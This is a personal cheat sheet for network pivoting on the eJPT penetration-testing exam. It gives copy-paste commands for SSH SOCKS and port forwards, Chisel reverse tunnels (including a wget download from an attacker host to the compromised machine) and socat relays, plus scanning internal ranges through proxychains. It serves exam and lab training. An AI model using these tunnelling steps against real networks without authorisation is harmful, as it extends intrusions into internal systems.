# eJPT — Pivoting Setup

Quick reference for setting up tunnels during the exam. Copy-paste ready.

---

## Step 1 — Identify the Pivot Opportunity

```bash
# On the compromised host — look for additional interfaces
ip a
ip route
arp -a
cat /etc/hosts
```

If you see a second subnet (e.g. `10.10.10.x` when you came in via `192.168.1.x`) → you need a tunnel.

---

## Option A — SSH Tunnel (preferred when SSH is available)

### Dynamic SOCKS proxy — route all tools through the pivot

```bash
# Run on attacker machine
ssh -D 1080 -N user@<compromised-host>

# Configure proxychains — 
nano /etc/proxychains4.conf
# Add at the bottom:
socks5 127.0.0.1  1080

# Now prefix any tool
proxychains nmap -sT -p 22,80,445 <internal-target>
proxychains crackmapexec smb <internal-range>
proxychains curl http://<internal-target>
```

### Local port forward — access one specific internal service

```bash
# Forward internal 10.10.10.5:80 → your localhost:8080
ssh -L 8080:10.10.10.5:80 -N user@<compromised-host>

# Then browse or scan locally
curl http://localhost:8080
nmap -sT -p 80 localhost
```

---

## Option B — Chisel (when SSH is not available)

```bash
# 1. Serve chisel from attacker
python3 -m http.server 8080

# 2. Download on compromised host
wget http://<attacker-ip>:8080/chisel
chmod +x chisel

# 3. Start server on attacker
./chisel server --reverse --port 9001

# 4. Connect from compromised host
./chisel client <attacker-ip>:9001 R:socks

# 5. Proxychains is now ready — socks5 127.0.0.1 1080
proxychains nmap -sT -p- <internal-target>
```

---

## Option C — Socat (simple single-port forward)

```bash
# On compromised host — forward port 8080 → internal 10.10.10.5:80
socat TCP-LISTEN:8080,fork TCP:10.10.10.5:80 &

# Now connect to compromised host on 8080 to reach internal service
curl http://<compromised-host>:8080
```

---

## Scanning Through Proxychains

```bash
# nmap MUST use -sT (TCP connect) through proxychains — SYN scan won't work
proxychains nmap -sT -p 22,80,443,445,3389,5985 <internal-target>

# For speed — scan common ports only first
proxychains nmap -sT --top-ports 100 <internal-target>
```

---

## Update Network Map

After setting up a tunnel, update [[01 - Network Map]]:

```
| From           | To (range)      | Method  | Command used |
| compromised IP | 10.10.10.0/24   | chisel  | ./chisel ... |
```